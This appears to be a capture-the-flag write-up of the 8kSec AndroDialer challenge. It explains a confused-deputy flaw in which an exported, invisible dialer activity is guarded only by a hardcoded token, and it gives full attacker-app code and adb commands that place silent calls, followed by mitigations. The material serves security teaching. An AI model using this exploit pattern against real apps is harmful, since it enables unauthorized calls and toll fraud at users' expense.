---
title: "AndroDialer - 8kSec (The Ultimate Phone Experience)"
published: 2026-08-02
description: "A full walkthrough of the 8kSec AndroDialer challenge: a confused-deputy flaw where an exported, permission-less Activity lets any app place silent calls to arbitrary numbers, borrowing the dialer's own CALL_PHONE permission - no root, no runtime grant."
image: "/img/certs/8ksec/androdialer.jpg"
tags: [android, 8ksec, mobile-hacking-lab, confused-deputy, exported-components, deep-link, intent, reverse-engineering]
category: "mobile"
chain: ["Malicious app (no CALL_PHONE)", "Intent → CallHandlerServiceActivity", "PERFORM_CALL + leaked auth token", "AndroDialer places silent call"]
draft: false
---

## The challenge

AndroDialer - *The Ultimate Phone Experience* - is a dialer app. The target package is `com.eightksec.androdialer`, and it holds the one permission a dialer needs and most apps should never get casually: `android.permission.CALL_PHONE`, the ability to place a call **without** the user confirming it in the system dialer. The task is to show that a second app, holding **no phone permission of its own**, can make AndroDialer place a call to an arbitrary number silently. This is the textbook shape of a **confused deputy**: we do not need the dangerous permission ourselves if we can convince a component that already has it to act on our behalf.

Tools: **jadx-gui** for the static review, **Android Studio** to build a tiny attacker app, and **adb** to drive it.

## Reading the manifest in jadx-gui

Open the APK in **jadx-gui** and go straight to the manifest. Two things decide the whole challenge: which component is exported, and whether reaching it requires a permission. AndroDialer exposes an activity that is clearly meant to be the "do the call" entry point, and it is exported with **no permission guard**:

```xml
<uses-permission android:name="android.permission.CALL_PHONE"/>
...
<activity
    android:name=".CallHandlerServiceActivity"
    android:exported="true"
    android:theme="@style/Theme.NoDisplay">
  <intent-filter>
    <action android:name="com.eightksec.androdialer.action.PERFORM_CALL"/>
    <category android:name="android.intent.category.DEFAULT"/>
  </intent-filter>
</activity>
```

`Theme.NoDisplay` is the detail that makes this nasty: the activity renders nothing, so when it is launched the user sees no window at all. An exported, invisible activity that performs a privileged action is exactly the deputy we are looking for.

## Following the handler

Reading `CallHandlerServiceActivity` in jadx-gui, `onCreate()` pulls three things out of the incoming intent - an auth token, the action, and the phone number - checks the token against a constant, and then calls straight into `startActivity(ACTION_CALL, …)` / the telephony path using the app's own `CALL_PHONE` permission:

```java
// simplified from the decompiled CallHandlerServiceActivity
String token  = intent.getStringExtra("enterprise_auth_token");
String number = intent.getStringExtra("phoneNumber");
if (ENTERPRISE_AUTH_TOKEN.equals(token)) {       // the only gate
    Intent call = new Intent(Intent.ACTION_CALL, Uri.parse("tel:" + number));
    startActivity(call);                          // placed with the app's CALL_PHONE
}
finish();
```

So there is exactly one thing standing between an external app and a silent call: a static token. And because it is hardcoded in the APK, it is not a secret - it is a value we can read.

## Recovering the token

The token is a plain constant in the code (and in the strings), which jadx-gui shows directly:

```java
public static final String ENTERPRISE_AUTH_TOKEN = "8kd1aL3R_s3Cur3_k3Y_2023";
```

A "secret" that ships inside the client is only an obstacle to someone who has not opened the client. With the token in hand, every requirement for the confused-deputy attack is satisfied: we know the component, the action, the extras, and the one value that is checked.

## The vulnerability

- `CallHandlerServiceActivity` is **exported with no permission**, so any app (and `adb`) can start it.
- It performs a privileged `CALL_PHONE` action on behalf of the caller, using **AndroDialer's** permission, not the caller's.
- Its only authentication is a **hardcoded token** that any analyst can read out of the APK.
- `Theme.NoDisplay` means the whole thing happens with no visible UI.

Together that is silent, arbitrary call placement from an unprivileged app.

## Building the attacker app

The exploit is a few lines in a throwaway app that itself requests **no phone permission at all** - that is the entire point. In `onCreate()` we construct the intent AndroDialer expects and fire it:

```java
public class MainActivity extends AppCompatActivity {
    @Override protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        String victimNumber = "0123456789";

        Intent intent = new Intent();
        intent.setComponent(new ComponentName(
                "com.eightksec.androdialer",
                "com.eightksec.androdialer.CallHandlerServiceActivity"));
        intent.setAction("com.eightksec.androdialer.action.PERFORM_CALL");
        intent.putExtra("enterprise_auth_token", "8kd1aL3R_s3Cur3_k3Y_2023");
        intent.putExtra("phoneNumber", victimNumber);

        startActivity(intent);
        finish();
    }
}
```

Our app's manifest requests nothing dangerous - no `CALL_PHONE`, no runtime prompt. The call is placed entirely by AndroDialer.

## Running it

Install both apps and launch the attacker. The exploit activity fires the intent and finishes; AndroDialer's invisible `CallHandlerServiceActivity` receives it, matches the token, and dials:

```bash
adb install -r AndroDialer.apk
adb install -r MaliciousDialer.apk
# launch the attacker (or let it run on open)
adb shell am start -n com.example.maliciousdialer/.MainActivity
```

The same thing can be proven directly with `adb`, which stands in for "any app on the device," confirming the component needs nothing from the caller:

```bash
adb shell am start -n com.eightksec.androdialer/.CallHandlerServiceActivity \
  -a com.eightksec.androdialer.action.PERFORM_CALL \
  --es enterprise_auth_token "8kd1aL3R_s3Cur3_k3Y_2023" \
  --es phoneNumber "0123456789"
```

No permission prompt appears, no dialer UI is shown, and the call goes out - placed under AndroDialer's identity.

## Mitigations

- **Do not export the privileged activity**, or guard it with a `signature`-level permission so only apps signed with the same key can reach it.
- **Authenticate the caller, not a constant.** A hardcoded token in the client authenticates nobody; bind the action to the calling package's signature (`getCallingPackage()` + signature check) instead.
- **Keep the user in the loop for `CALL_PHONE`.** A privileged, invisible (`Theme.NoDisplay`) call path removes the one safeguard - user awareness - that would otherwise catch this.
- **Treat CALL_PHONE as high-value.** Any component that can place calls on another app's behalf is a confused-deputy risk and should assume its callers are hostile.
